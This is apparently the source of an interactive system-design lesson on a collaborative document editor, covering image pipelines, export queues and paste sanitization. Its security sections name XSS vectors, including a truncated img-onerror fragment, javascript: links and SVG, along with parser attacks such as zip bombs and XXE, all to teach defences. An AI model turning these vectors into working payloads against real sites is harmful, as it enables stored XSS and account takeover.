  { title: '0 ms: local preview', html: 'The client shows the image from a <code>blob:</code> URL immediately and computes SHA-256 in a worker.' },
  { title: 'Initiate', html: '<code>POST /v1/docs/{doc}/blobs:initiate {sha256, bytes, mime}</code> → authz (editor?), quota, size ≤ 50 MB, per-tenant <b>dedupe</b> by SHA-256, insert <code>blobs</code> row <code>status=pending</code>, return a <b>V4 signed PUT URL</b> (15 min, content-type and length bound).' },
  { title: 'Upload direct to object storage', html: 'Browser → GCS. Our API tier never carries the bytes (at S5 ≈ 4 K uploads/s × 2 MB ≈ 8 GB/s that we do not have to proxy). Resumable uploads for big files.' },
  { title: 'Finalize → Pub/Sub → image worker', html: 'Sniff the real type from magic bytes, reject decompression bombs (pixel limit), strip EXIF (GPS!), malware scan, write renditions <code>w200/w800/w1600.webp</code>, set <code>status=ready</code>. Idempotent by <code>blob_id</code>: redelivery is harmless.' },
  { title: 'Embed op', html: 'Client sends <code>insert(i, "\\uFFFC", {blob_id, w, h})</code>. Collaborators get the op in &lt; 100 ms and fetch the rendition.' },
  { title: 'Serve via CDN with short-lived signed URLs', html: 'The doc load returns image URLs signed for ~5 min after an ACL check. The CDN validates the signature at the edge and caches the bytes by <code>blob_id+w</code> (signature excluded from the cache key). Images are served from a <b>separate sandbox domain</b> so a malicious SVG can never run script in the docs origin.' },
])}
${c.tabs([
  { label: 'Initiate upload (Go)', html: c.code(CODE.goSigned, { lang: 'go', title: 'Signed URL + dedupe' }) },
  { label: 'blobs table (SQL)', html: c.code(CODE.sqlBlobs, { lang: 'sql', title: 'blobs: S2 schema + pipeline columns' }) },
])}

${c.lab('Image upload flow: signed URL → object storage → worker → CDN', 'Run an upload and watch each hop. Switch to "proxy through API" to see who carries the bytes, tick "same image already uploaded" for dedupe, and inject failures: an expired signed URL, a worker crash, a fake PNG, or a revocation while the image sits in a public CDN cache.', `
<div class="controls">
  <label>Path <select id="iu-path">
    <option value="signed" selected>Signed URL, direct to GCS</option>
    <option value="proxy">Proxy bytes through API servers</option>
  </select></label>
  <label>Image size <select id="iu-size">
    <option value="0.3">300 KB screenshot</option>
    <option value="3" selected>3 MB phone photo</option>
    <option value="12">12 MB camera RAW-ish JPEG</option>
    <option value="60">60 MB (over the limit)</option>
  </select></label>
  <label>Failure <select id="iu-fail">
    <option value="none" selected>None</option>
    <option value="expired">Laptop sleeps → signed URL expired</option>
    <option value="worker">Image worker crashes (decompression bomb)</option>
    <option value="mime">"PNG" is actually SVG with script</option>
    <option value="revoke">Viewer revoked after image was seen</option>
  </select></label>
  <label>CDN mode <select id="iu-cdn">
    <option value="public">Public cache, unguessable URL, max-age 1 day</option>
    <option value="signed" selected>Signed URLs (5 min) validated at the edge</option>
  </select></label>
  <label><input type="checkbox" id="iu-dup"> Same image already uploaded</label>
  <button class="btn btn-primary btn-sm" id="iu-run">Upload</button>
</div>
<div class="iu-nodes" id="iu-nodes"></div>
<div class="grid-2">
  <div class="iu-steps" id="iu-steps"></div>
  <div><div class="log" id="iu-log"></div></div>
</div>
${c.stats([
  { label: 'Uploader sees image', value: '–', id: 'iu-s-local' },
  { label: 'Collaborators see image', value: '–', id: 'iu-s-collab' },
  { label: 'Bytes through API tier (this upload)', value: '–', id: 'iu-s-api' },
  { label: 'At S5 peak (~4 K uploads/s)', value: '–', id: 'iu-s-scale' },
  { label: 'Revocation exposure window', value: '–', id: 'iu-s-leak' },
])}
`)}

${c.dialogue([
  { who: 'i', text: 'Alice removes Bob from a doc. Bob had the doc open yesterday and copied an image URL. Can he still load the image?' },
  { who: 'bad', text: 'No, the URL is a random UUID, nobody can guess it.' },
  { who: 'note', text: 'Unguessable is not the same as revocable. Bob already has the URL, so do browser history, chat logs, and anyone Bob forwarded it to. With a public CDN cache and max-age 1 day it keeps working for a day; without expiry, forever.' },
  { who: 'c', text: 'Image URLs are capabilities, so they must expire. The doc load mints URLs signed for ~5 minutes after the ACL check; the editor refreshes them while the doc is open. The CDN validates the signature at the edge and caches by blob and width, not by signature, so the hit rate stays high. After revocation Bob cannot mint a new URL, and his old one dies within 5 minutes. For a hard takedown such as DMCA or a leaked secret, we also purge the CDN key and delete the renditions.' },
  { who: 'i', text: 'What about "anyone with the link" docs?' },
  { who: 'c', text: 'Same flow. The ACL check passes for the link token, so minting succeeds while the doc is link-shared and stops the moment link sharing is turned off.' },
])}

<h2>6. Export & import workers: PDF / DOCX without blocking anyone</h2>
<p>Export is the opposite of an op. It is rare, CPU-heavy, and its cost varies by four orders of magnitude: a 2-page memo renders in ~1 s, a 340-page handbook with 200 images takes 1–4 minutes. Treat it as a <b>batch job</b>, never as work inside a request.</p>
${c.table(['Stage', 'Exports/s (peak)', 'How', 'What breaks next'], [
  ['S0–S1', '&lt; 1', 'Synchronous in the web request (headless renderer), 30 s timeout', 'One big doc ties up a request thread; LB timeouts'],
  ['S2', '~5', 'Job row + Redis queue + 4 workers; client polls <code>GET /exports/{id}</code>', 'One FIFO: a few big docs block every memo (head-of-line)'],
  ['S3', '~60', 'Kafka/PubSub <code>export-small</code> + <code>export-large</code> lanes, size classified up front from the snapshot\'s char count', 'Storms of the same doc (all-hands handbook)'],
  ['S4', '~200', '+ cache by <code>(doc_id, rev, format, renderer_version)</code>, singleflight coalescing, per-tenant fair share on the large lane', 'Global latency to the worker pool, data residency'],
  ['S5', '~350', 'Workers in the doc\'s <b>home region</b> (EU docs render in the EU); results expire after 1 h', '—'],
])}
<p class="small">S5 derivation: 250 M DAU × ~0.04 exports/user/day ≈ 10 M/day ≈ 115/s avg, ×3 peak ≈ 350/s. At ~2 CPU-s per average job that is ~700 cores at peak, plus a long tail of large docs.</p>
${c.diagram(`
 click "Download PDF"          API                         queues (by size, decided BEFORE rendering)       workers (sandboxed, no network)
 ┌────────────┐  POST /exports  ┌───────────────┐  chars ≤ 200 K  ┌──────────────────┐   ┌────────────────────────────────┐
 │  client    │ ──────────────▶ │ ACL check,    │ ───────────────▶│ export-small     │──▶│ pool A: timeout 30 s, many     │
 │  polls /   │                 │ pin rev=head, │                 └──────────────────┘   └────────────────────────────────┘
 │  push when │ ◀── 202 + id ── │ cache lookup  │  chars > 200 K  ┌──────────────────┐   ┌────────────────────────────────┐
 │  ready     │                 │ (doc,rev,fmt) │ ───────────────▶│ export-large     │──▶│ pool B: timeout 10 min, fair   │
 └────────────┘                 └───────────────┘                 │ (per-tenant fair)│   │ share per tenant, 2 GiB sandbox│
        ▲                                                          └──────────────────┘   └───────────────┬────────────────┘
        └──────────── signed GET URL (15 min) to exports/{doc}/{rev}/{fmt} in GCS ◀──────────────────────────┘
`, 'Classify by size before rendering; give each class its own pool and timeout; cache by doc+rev+format.')}
${c.code(CODE.pyExport, { lang: 'python', title: 'Export worker: cache, singleflight, per-lane deadline' })}

${c.lab('Export worker queue: FIFO vs size lanes vs lanes + cache', 'Jobs arrive continuously: most are small (1–4 s), a few are huge (40–240 s). Press "Handbook storm": 40 people export the same 340-page doc. In a single FIFO the big jobs occupy every worker, small exports wait, time out, retry, and amplify the load. Split the lanes, then add caching and coalescing.', `
<div class="controls">
  <label>Queueing <select id="ex-mode">
    <option value="fifo" selected>One FIFO, one pool</option>
    <option value="split">Small / large lanes (25 % of workers on large, 10 min timeout)</option>
    <option value="cache">Lanes + cache (doc, rev, fmt) + singleflight</option>
  </select></label>
  <label>Workers <input type="range" id="ex-workers" min="4" max="48" step="4" value="24"> <span class="control-val" id="ex-workers-v">24</span></label>
  <label>Arrivals/s <input type="range" id="ex-rate" min="1" max="12" value="4"> <span class="control-val" id="ex-rate-v">4</span></label>
  <label>Small-lane timeout <select id="ex-timeout">
    <option value="30" selected>30 s</option>
    <option value="60">60 s</option>
    <option value="120">120 s</option>
  </select></label>
  <label><input type="checkbox" id="ex-retry" checked> Retry timed-out jobs (up to 3×)</label>
  <button class="btn btn-danger btn-sm" id="ex-storm">Handbook storm (40 × 340 pages)</button>
  <button class="btn btn-ghost btn-sm" id="ex-reset">Reset</button>
</div>
<div class="legend"><span><b style="background:#16a34a"></b>small job</span><span><b style="background:#7c3aed"></b>large job</span><span><b style="background:#dc2626"></b>about to time out (&gt; 80 % of budget)</span><span><b style="background:#1e293b"></b>idle</span><span><b style="border:1px dashed #475569"></b>lane divider</span></div>
<div class="ex-workers" id="ex-workers-grid"></div>
<div class="ex-q" id="ex-q"></div>
${c.stats([
  { label: 'Small-export latency p95 (last 60 s)', value: '–', id: 'ex-s-p95' },
  { label: 'Users gave up (> 30 s spinner)', value: '0', id: 'ex-s-abandon' },
  { label: 'Timeouts', value: '0', id: 'ex-s-to' },
  { label: 'Worker time wasted on timed-out runs', value: '0 %', id: 'ex-s-waste' },
  { label: 'Utilization', value: '–', id: 'ex-s-util' },
])}
<div class="grid-2 charts">
  <canvas id="ex-c-q"></canvas>
  <canvas id="ex-c-lat"></canvas>
</div>
<div id="ex-log"></div>
`)}
${c.callout('warn', 'Import is the dangerous direction', 'DOCX is a zip of XML: zip bombs, XML external entities (XXE), billion-laughs, embedded OLE objects, and font files that crash parsers. Imports run in a <b>sandbox with no network</b> (gVisor/Firecracker), with CPU, memory and output-size limits and XML parsing with external entities disabled. The result goes through the same allowlist converter as paste.')}

<h2>7. Paste & import sanitization: the XSS boundary</h2>
<p>A clipboard is untrusted input from any website. If pasted HTML ever reaches <code>innerHTML</code> in the docs origin, the script runs <b>as the user</b>, and through the doc it runs for every collaborator who opens it (stored XSS). The only safe design is to <b>parse into an inert document, convert to your model through an allowlist, and render from the model</b>.</p>
${c.table(['Approach', 'What happens', 'Verdict'], [
  ['Insert pasted HTML', 'Scripts, <code>onerror</code>, <code>javascript:</code> links and iframes run in your origin', 'Never'],
  ['Blocklist (strip &lt;script&gt;)', 'Misses <code>&lt;img onerror&gt;</code>, <code>javascript:</code> URLs, SVG, <code>srcdoc</code>, mutation XSS…', 'Always loses: the list of vectors is unbounded'],
  ['Allowlist → own model', 'Keep only text + marks + blocks + tables + images you understand; everything else is unwrapped or dropped', 'Correct. Rendering from the model means pasted HTML never exists in the DOM'],
  ['Same-editor fast path', 'Docs → Docs copy also puts a private MIME type with the exact model slice on the clipboard', 'Lossless and safe; still validate it like any op'],
])}
${c.code(CODE.jsSanitize, { lang: 'js', title: 'Allowlist paste → model' })}

${c.lab('Paste sanitizer: what survives?', 'Pick a clipboard source (or edit the HTML), choose a sanitizer and run it. The input is parsed with DOMParser in an inert document, so nothing executes here. The output on the right is rebuilt from the resulting model, not from the input. Red rows are XSS vectors that would execute in the docs origin.', `
<div class="controls">
  <label>Clipboard from <select id="ps-preset">
    <option value="web" selected>A web page (malicious)</option>
    <option value="word">Microsoft Word</option>
    <option value="gdocs">Another Google Doc</option>
    <option value="excel">Excel: 2 000 rows × 20 columns</option>
  </select></label>
  <label>Sanitizer <select id="ps-mode">
    <option value="raw">None (insert HTML)</option>
    <option value="block">Blocklist (strip &lt;script&gt;)</option>
    <option value="allow" selected>Allowlist → model</option>
  </select></label>
  <button class="btn btn-primary btn-sm" id="ps-run">Paste</button>
</div>
<textarea id="ps-in" spellcheck="false"></textarea>
${c.stats([
  { label: 'Clipboard HTML', value: '–', id: 'ps-s-in' },
  { label: 'Model chars produced', value: '–', id: 'ps-s-out' },
  { label: 'Removed / rewritten', value: '–', id: 'ps-s-rm' },
  { label: 'XSS vectors that would run', value: '–', id: 'ps-s-xss' },
  { label: 'Est. main-thread cost (phone)', value: '–', id: 'ps-s-cost' },
])}
<div class="grid-2" style="margin-top:10px">
  <div><b style="font-size:12.5px">What the sanitizer did</b><div class="ps-list" id="ps-list"></div></div>
  <div class="ps-out"><b style="font-size:12.5px">Result</b><div class="ps-prev" id="ps-prev"></div><b style="font-size:12.5px;display:block;margin-top:8px">Ops sent to the collab server</b><pre id="ps-ops">–</pre></div>
</div>
`)}

<h2>8. Rich content from S0 to S5</h2>
${c.table(['Stage', 'Doc model & loading', 'Images', 'Export / import', 'Paste'], [
  ['S0 (1 K docs)', 'Whole-doc HTML in <code>documents.content</code>', 'base64 inside the HTML (docs balloon to MBs)', 'Synchronous in request', 'innerHTML (XSS waiting to happen)'],
  ['S1 (100 K docs)', 'Linear model + runs, op log + snapshots every 500 ops', 'Object storage, URL in the model', 'Sync, 30 s timeout', 'Allowlist → model'],
  ['S2 (20 M docs)', 'Same; invariant validator on the collab server', '<code>blobs</code> table, signed upload URLs, worker thumbnails', 'Job queue + 4 workers', '+ same-editor fast path'],
  ['S3 (500 M docs)', 'Snapshots in GCS: chunked + manifest for big docs', 'Pub/Sub image pipeline, CDN, sandbox domain', 'Size lanes on Kafka/PubSub', 'Big pastes parsed in a Web Worker'],
  ['S4 (5 B docs)', 'Virtualized layout; lazy chunks; op tail limited by history tiering', 'Signed URLs at the edge, per-tenant dedupe (~20–30 % bytes saved), ~20 PB/yr growth (1/5 of S5)', '+ cache + singleflight + per-tenant fairness', 'Server caps op size; paste split into batches'],
  ['S5 (20 B+ docs)', 'Chunks in the home region', 'Buckets per region (residency), CDN global', 'Workers in home region', '—'],
])}
<p class="small">Image storage derivation: ~250 M DAU × ~0.5 images/day × ~2 MB original + ~0.3 MB renditions ≈ 290 TB/day before dedupe ≈ 100 PB/yr. Most of it is cold after 30 days, so tier it (Standard → Nearline/Coldline). The image path, not the op log, dominates storage bytes.</p>

<h2>9. What breaks</h2>
${c.scenario({
  title: 'The 900-page contract crashes every phone that opens it',
  severity: 'high',
  context: 'Legal keeps a 1 M-char master agreement with 120 scanned signature images. The mobile app loads the full snapshot and lays out every page before first paint.',
  symptoms: ['Crash reports cluster on one doc_id, iOS "jetsam" kills at ~350 MB', '"Opening…" spinner for 20+ s on Android before the crash', 'Offline ops typed while it was loading are lost with the tab'],
  rootCause: 'Open = download 1.1 MB + parse + lay out 340 pages + decode 120 images at once. Memory ≈ 60 MB app + 60 MB model + 200 MB DOM + 230 MB decoded images.',
  impact: 'The most important doc in the company cannot be opened on mobile; unsynced ops are lost on crash (violates "an acknowledged op is never lost" from the user\'s point of view if the local queue was not persisted).',
  solutions: [
    { name: 'Chunked snapshot + virtualized layout', how: 'Manifest + first chunk + op tail at open; lay out viewport ± 3 pages; keep the rest as compact text; OT maps indices with chunk lengths.', pros: ['Memory bounded by the viewport, not doc size', 'First paint ~1 s even at the limit'], cons: ['Scrollbar estimates jump', 'Find-in-doc and print need the full text (fetch compact text in background)'], when: 'Any doc above ~100 K chars, on every client.' },
    { name: 'Lazy, right-sized images', how: 'Fetch only images near the viewport, at w=800 (~60 KB, 1.9 MB decoded), and release decoded bitmaps when they scroll far away.', pros: ['Decoded image memory drops ~20×'], cons: ['Brief placeholders while scrolling fast'], when: 'Always.' },
    { name: 'Persist the pending-op queue (IndexedDB) before acknowledging locally', how: 'Typed ops survive a tab crash and are resent with the same client_seq (idempotent).', pros: ['A crash no longer loses work'], cons: ['Write amplification on the device'], when: 'Always; it is also what offline mode needs.' },
  ],
  takeaway: 'Doc size limits are about the worst device, not the server. Bound memory by the viewport.',
})}
${c.scenario({
  title: 'A revoked contractor still loads the diagrams',
  severity: 'critical',
  context: 'Images are served from a public CDN path <code>/img/{uuid}</code> with <code>Cache-Control: public, max-age=86400</code>. A contractor is removed from a design doc after their engagement ends.',
  symptoms: ['Audit finds image fetches from the contractor\'s IP after the revocation', 'URLs show up in a public chat export, still working weeks later', 'Cache purge "fixes" it, but only for that URL'],
  rootCause: 'Unguessable ≠ revocable: the URL itself is the capability, it never expires, and the CDN serves it without asking anyone.',
  impact: 'Confidential content (architecture diagrams, screenshots of financials) available to people with no access. Compliance and trust incident.',
  solutions: [
    { name: 'Short-lived signed URLs, validated at the edge', how: 'Mint per-load URLs (~5 min) after the ACL check; the editor refreshes them; the CDN checks the signature and caches by blob+width.', pros: ['Exposure ≤ 5 min after revocation', 'Cache hit rate unchanged'], cons: ['URL refresh logic in clients', 'Cannot hot-link images outside Docs (by design)'], when: 'Default for all doc images.' },
    { name: 'Signed cookies scoped to the image domain', how: 'One cookie per session/doc covering /img/{doc}/*, instead of signing each URL.', pros: ['Fewer signatures; URLs stay stable for caching in the page'], cons: ['Cookie scope management; third-party cookie restrictions on embeds'], when: 'Docs with hundreds of images.' },
    { name: 'Hard takedown path', how: 'For legal/secret leaks: delete renditions, purge CDN keys, mark the blob <code>quarantined</code> so minting fails.', pros: ['Immediate'], cons: ['Manual / ops-driven'], when: 'Incidents, DMCA, leaked credentials in screenshots.' },
  ],
  takeaway: 'Every URL to private bytes is a capability: give it an expiry, and make the CDN check it.',
})}
${c.scenario({
  title: 'The handbook export storm: every "Download as PDF" times out',
  severity: 'high',
  context: 'HR announces the new 340-page handbook at an all-hands; 400 people press Download PDF within 2 minutes. Exports share one FIFO with a 30 s timeout and automatic retries.',
  symptoms: ['Export p95 goes from 3 s to "never"', 'Worker CPU 100 %, yet completed exports/s drops', 'Timeout and retry counters climb together'],
  rootCause: 'Head-of-line blocking: 120-s jobs occupy every worker; they always exceed the 30 s budget, get killed and retried (3×), so the pool does 3× useless work while small jobs wait behind them. All 400 jobs render the identical (doc, rev, format).',
  impact: 'Nobody in the company can export anything for an hour; support tickets; the CPU bill spikes for zero output.',
  solutions: [
    { name: 'Classify by size before rendering, separate lanes and timeouts', how: 'The snapshot\'s char count is known up front: > 200 K chars → export-large (10 min budget, ~25 % of workers, per-tenant fair share).', pros: ['Small exports keep their p95 regardless of large ones'], cons: ['Two pools to size; large lane may queue'], when: 'From S2 onwards.' },
    { name: 'Cache + singleflight on (doc_id, rev, format, renderer_version)', how: 'Export pins a rev; identical requests coalesce onto one in-flight render and later ones hit the cached file.', pros: ['400 requests → 1 render'], cons: ['Stale if users expect "latest" (pin rev = head at request time is the right semantics)'], when: 'Always; storms are always the same doc.' },
    { name: 'Do not retry deterministic timeouts', how: 'A timeout on the same input will time out again: fail fast and reroute to the large lane or email the result when done.', pros: ['Removes retry amplification'], cons: ['Need to tell transient (worker died) from deterministic (too big)'], when: 'Always.' },
  ],
  takeaway: 'Heterogeneous jobs need separate queues, classification before work, and idempotent caching; retries of deterministic failures are a self-inflicted DDoS.',
})}
${c.scenario({
  title: 'Pasted web content runs script for every collaborator',
  severity: 'critical',
  context: 'A new "paste with formatting" path inserted clipboard HTML into a contenteditable, then serialized the DOM back into the model. An <code>&lt;img src=x onerror=…&gt;</code> fired during that DOM step.',
  symptoms: ['Bug bounty report: cookie exfiltration from the docs origin', 'Requests to an unknown domain from logged-in sessions', 'Only some docs, the ones that contained the pasted snippet'],
  rootCause: 'Untrusted HTML touched a live DOM in a privileged origin. A blocklist removed <code>&lt;script&gt;</code> but not event handlers, <code>javascript:</code> links or SVG.',
  impact: 'Account takeover for anyone opening the doc (stored XSS), across tenants if the doc was shared externally.',
  solutions: [
    { name: 'Inert parse + allowlist → model', how: 'DOMParser (inert), walk with an allowlist, emit model ops; render only from the model.', code: { code: CODE.jsSanitize, lang: 'js', title: 'Allowlist converter' }, pros: ['Closes the class of bugs, not one vector'], cons: ['Loses exotic formatting'], when: 'The only acceptable design.' },
    { name: 'Defense in depth', how: 'Strict CSP (no inline script, nonce-based), Trusted Types to make innerHTML sinks fail closed, sandbox domain for user content (images, embeds).', pros: ['A sanitizer bug is not automatically an XSS'], cons: ['Migration effort for legacy code'], when: 'Always, from S2.' },
    { name: 'Server-side validation of ops', how: 'Reject link attrs with non-http(s)/mailto schemes and unknown attrs in style runs at the collab server.', pros: ['A compromised or old client cannot store poison'], cons: ['Schema to maintain on both sides'], when: 'Always.' },
  ],
  takeaway: 'Paste is an input boundary: parse inert, allowlist into your model, never render foreign HTML.',
})}
${c.scenario({
  title: 'A 40 000-cell spreadsheet paste freezes everyone in the doc',
  severity: 'medium',
  context: 'A user pastes 2 000 × 20 cells from Excel into a doc that 30 people have open.',
  symptoms: ['Paster\'s tab freezes ~10 s', 'Collaborators\' editors stall when the giant op arrives', 'Collab server logs a 4 MB op; op log write latency spikes for that shard'],
  rootCause: 'Parsing and laying out 40 K cells on the main thread, then sending one op with ~1 MB of markers and text that every client must transform against and lay out.',
  impact: 'p99 op ack for the whole doc goes past 200 ms; mobile collaborators may OOM.',
  solutions: [
    { name: 'Parse in a Web Worker and cap the size', how: 'Convert off the main thread; above ~20 K cells offer "paste as plain text" or "link a Sheet".', pros: ['UI stays responsive'], cons: ['Product decision on limits'], when: 'Always.' },
    { name: 'Server op-size limit + batched commit', how: 'Collab server rejects op messages > ~256 KB; client splits a big paste into N ops that are committed in consecutive revs as one undo group.', pros: ['Bounded per-op cost for every collaborator'], cons: ['Collaborators may briefly see a partial paste'], when: 'From S1.' },
  ],
  takeaway: 'Every input that can be large must be bounded at the client, the wire and the server.',
})}

<h2>10. Hard follow-up questions</h2>
${c.details('Why not a CRDT tree (Yjs XmlFragment) and skip OT?', '<p>Perfectly defensible, especially for offline-heavy and peer-to-peer use. Costs: per-character metadata (ids, tombstones) often 2–5× the text before GC, harder to garbage-collect without a central server, and tree CRDTs have their own anomalies (concurrent moves, interleaving). With a central server that already orders ops (our collab server), OT over a linear model is smaller and simpler. Say what you would measure: snapshot size, load time of a 1 M-char doc, tombstone GC.</p>')}
${c.details('How do comment anchors survive edits?', '<p>An anchor is a named range <code>{start_rev, start, end}</code> (DESIGN.md <code>comments.anchor</code>). The collab server (or the client on load) transforms it through every op after <code>start_rev</code> exactly like a cursor: inserts before it shift it, deletes inside shrink it, a fully deleted range collapses and the comment becomes "orphaned" (shown with the quoted text). Re-basing anchors at each snapshot keeps the transform tail short.</p>')}
${c.details('How does Ctrl+F work if only page 1 is loaded?', '<p>The compact text of all chunks is prefetched at idle (1.02 M chars ≈ 1 MB as a string, fine on any device), so find runs locally; only <i>layout</i> is lazy. For very slow networks, find-in-doc can call the server, which searches the snapshot + op tail at a rev and returns indices.</p>')}
${c.details('Two users: one inserts a table at index 50, the other deletes [40, 60). What happens?', '<p>Transform treats the 11 marker+text chars as an atomic insert at 50: the delete is split around it (delete [40,50) and [61,71) in the new coordinates) so the table survives intact, which is the same as inserting inside a deleted range in plain-text OT. The validator then confirms the result. The alternative policy, "the delete wins and removes the table", is surprising to users; prefer preserving inserts.</p>')}
${c.details('Why pin export to a rev instead of "latest"?', '<p>Determinism and caching: <code>(doc_id, rev, format, renderer_version)</code> uniquely identifies the bytes, so 400 identical clicks are one render, retries are idempotent, and the PDF matches what the user saw when they clicked. Rendering "latest" while 30 people type would give every requester a different file and no cache hits.</p>')}
${c.details('Who garbage-collects blobs?', '<p>An image deleted from the doc is still referenced by version history. Mark & sweep: weekly, scan snapshots + history chunks within retention for <code>blob_id</code>s and mark them; delete unmarked blobs older than the retention plus a grace period. Dedupe makes it reference-counted across docs in a tenant, so never delete on op.</p>')}
${c.details('How is an image fetched from a URL during paste or import safe?', '<p>The server fetches it through an egress proxy that blocks private IP ranges and metadata endpoints (SSRF), follows a bounded number of redirects, caps bytes and time, then pushes it through the same blob pipeline (sniff, strip, renditions). The client never hot-links third-party images (tracking pixels, mixed content).</p>')}

${c.quiz([
  { q: 'Why does a linear text + runs model make OT simpler than a tree model?', options: ['It uses less memory', 'Only insert/delete/style over integer indices: 9 transform pairs', 'Trees cannot store tables', 'Runs compress better'], answer: 1, explain: 'Structure becomes marker chars, so OT stays three op types over one sequence. The cost is invariant validation.' },
  { q: 'In the linear model, what prevents an op from deleting half a table?', options: ['The type system', 'The collab server validates ops against structure invariants and rejects or widens the range', 'Clients never do that', 'The CDN'], answer: 1, explain: 'A linear sequence can represent invalid structure; the server must enforce invariants before assigning a rev.' },
  { q: 'What is the right way to open a 1.02 M-char doc on a phone?', options: ['Download and lay out everything, but faster', 'Manifest + first chunk + op tail; virtualized layout; lazy, right-sized images', 'Refuse to open it', 'Render it to PDF server-side'], answer: 1, explain: 'Memory must be bounded by the viewport; chunk lengths let OT work on unloaded parts.' },
  { q: 'Why upload images with a signed URL directly to object storage?', options: ['It is the only API GCS has', 'Bytes skip the API tier (≈ 8 GB/s at S5), while the API still enforces authz, size, type and dedupe at initiate', 'Signed URLs make images public', 'It avoids thumbnails'], answer: 1, explain: 'The control path (initiate) stays with you; the data path goes straight to storage.' },
  { q: 'A user lost access. How long can they still load images if URLs are signed for 5 minutes and validated at the CDN edge?', options: ['Forever', 'Until CDN max-age (1 day)', 'At most ~5 minutes', 'Zero seconds, always'], answer: 2, explain: 'They cannot mint new URLs; existing ones expire. Purge for a hard takedown.' },
  { q: 'Export p95 collapsed during a storm of the same 340-page doc. Best combination?', options: ['More retries and a longer timeout for everyone', 'Size lanes classified up front + cache/singleflight on (doc, rev, format) + no retries on deterministic timeouts', 'A bigger single FIFO', 'Render on the client'], answer: 1, explain: 'Isolate heavy jobs, coalesce identical work, stop retry amplification.' },
  { q: 'Which paste strategy is safe?', options: ['Strip &lt;script&gt; tags', 'Insert HTML into a sandboxed iframe in the docs origin', 'Parse inert with DOMParser, allowlist into the model, render only from the model', 'Escape < and > and insert'], answer: 2, explain: 'Blocklists always miss a vector; only allowlisting into your own model closes the class.' },
  { q: 'Why does the doc model store blob_id instead of image bytes?', options: ['Ops would carry MBs to every collaborator, the op log and every snapshot', 'Bytes cannot be in protobuf', 'For SEO', 'Because of CRDTs'], answer: 0, explain: 'Ops stay ~120–200 B; bytes take their own path with dedupe, renditions and CDN.' },
])}

${c.takeaways([
  'Model a doc as <b>one linear sequence + attribute runs + marker chars</b>: three OT op types, one coordinate system. Enforce structure with a <b>server-side validator</b>.',
  'Tables/lists/images are markers with attributes; images are <b>references</b> (<code>blob_id</code>), never bytes.',
  'Large docs: chunked snapshots + manifest, open with first chunk + op tail, <b>virtualize layout</b>, lazy right-sized images. Memory must scale with the viewport.',
  'Images: initiate (authz, quota, dedupe) → <b>signed URL direct upload</b> → worker (sniff, strip, renditions) → embed op → <b>short-lived signed URLs at the CDN</b> on a sandbox domain.',
  'Export: classify by size first, separate lanes and timeouts, cache + singleflight on <code>(doc, rev, format)</code>, never retry deterministic timeouts.',
  'Paste/import is an XSS and DoS boundary: inert parse, allowlist into the model, bounded size, sandboxed converters.',
])}
`;
  }

  function esc(s) { return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;'); }
  function setStat(root, id, v, tone) {
    const el = root.querySelector(id);
    if (!el) return;
    el.querySelector('.stat-value').textContent = v;
    el.className = 'stat' + (tone ? ' stat-' + tone : '');
  }

  // ---------------- Lab 1: document model explorer ----------------
  function wireModelLab(root, ctx) {
    const $ = (s) => root.querySelector(s);
    const TS = '\u0010', TE = '\u0011', RS = '\u0012', CS = '\u001c', OBJ = '\ufffc';
    const MARKERS = { [TS]: '⟦T', [TE]: 'T⟧', [RS]: 'R', [CS]: 'C' };
    const MARKER_NAME = { [TS]: 'table start', [TE]: 'table end', [RS]: 'row', [CS]: 'cell' };
    let doc = [];
    let anchor = null;
    let blobN = 0;

    function seed() {
      doc = [];
      const add = (s, a) => { for (const ch of s) doc.push({ ch, a: Object.assign({}, a || {}) }); };
      const nl = (blk) => doc.push({ ch: '\n', a: {}, blk });
      add('Q3 Plan'); nl('h1');
      add('Ship '); add('search', { b: true }); add(' and fix export.'); nl('p');
      add('Owner: Alice'); nl('li');
      add('Due: Friday'); nl('li');
    }
    const isText = (c0) => c0 && c0.ch !== '\n' && !MARKERS[c0.ch] && c0.ch !== OBJ;
    const markKey = (a) => (a.b ? 'b' : '') + (a.i ? 'i' : '') + (a.link ? 'l' : '');
    const marksOf = (a) => [a.b && 'strong', a.i && 'em', a.link && 'link'].filter(Boolean);
    const clone = (d) => d.map((c0) => ({ ch: c0.ch, a: Object.assign({}, c0.a), blk: c0.blk, blob: c0.blob }));

    function parse(d) {
      const blocks = [];
      let para = null, table = null, row = null, cell = null;
      for (let i = 0; i < d.length; i++) {
        const c0 = d[i], ch = c0.ch;
        if (table) {
          if (ch === RS) {
            if (!d[i + 1] || d[i + 1].ch !== CS) return { err: 'row without a cell @' + i };
            row = { idx: i, cells: [] }; table.rows.push(row); cell = null;
          } else if (ch === CS) {
            if (!row) return { err: 'cell outside a row @' + i };
            cell = { idx: i, items: [] }; row.cells.push(cell);
          } else if (ch === TE) { table.end = i; blocks.push(table); table = row = cell = null; }
          else if (ch === TS) return { err: 'nested table @' + i };
          else if (ch === '\n') return { err: 'paragraph break inside a table cell @' + i };
          else { if (!cell) return { err: 'text between table markers @' + i }; cell.items.push({ i, c: c0 }); }
        } else {
          if (ch === TS) {
            if (para) return { err: 'table must start at a paragraph boundary @' + i };
            if (!d[i + 1] || d[i + 1].ch !== RS) return { err: 'table must start with a row @' + i };
            table = { kind: 'table', idx: i, rows: [] };
          } else if (ch === RS || ch === CS || ch === TE) return { err: 'table ' + MARKER_NAME[ch] + ' marker outside a table @' + i };
          else if (ch === '\n') { blocks.push({ kind: 'para', blk: c0.blk || 'p', items: para ? para.items : [], nl: i }); para = null; }
          else { if (!para) para = { items: [] }; para.items.push({ i, c: c0 }); }
        }
      }
      if (table) return { err: 'unterminated table (no end marker)' };
      if (para) return { err: 'doc must end with a paragraph break' };
      return { blocks };
    }
    const pStart = (b) => (b.items.length ? b.items[0].i : b.nl);

    function build(blocks, len) {
      const map = new Array(len + 1).fill(0);
      let pos = 0;
      const rootN = { t: 'doc', kids: [] };
      function inline(items, parent) {
        let cur = null;
        items.forEach(({ i, c: ch }) => {
          map[i] = pos; pos++;
          if (ch.ch === OBJ) { parent.kids.push({ t: 'image', attrs: 'blob=' + ch.blob, kids: [] }); cur = null; return; }
          const k = markKey(ch.a);
          if (cur && cur.k === k) cur.text += ch.ch;
          else { cur = { t: 'text', text: ch.ch, k, marks: marksOf(ch.a), a: ch.a }; parent.kids.push(cur); }
        });
      }
      function para(b, parent, type, attrs) {
        const n = { t: type, attrs, kids: [] }; parent.kids.push(n);
        pos++;
        inline(b.items, n);
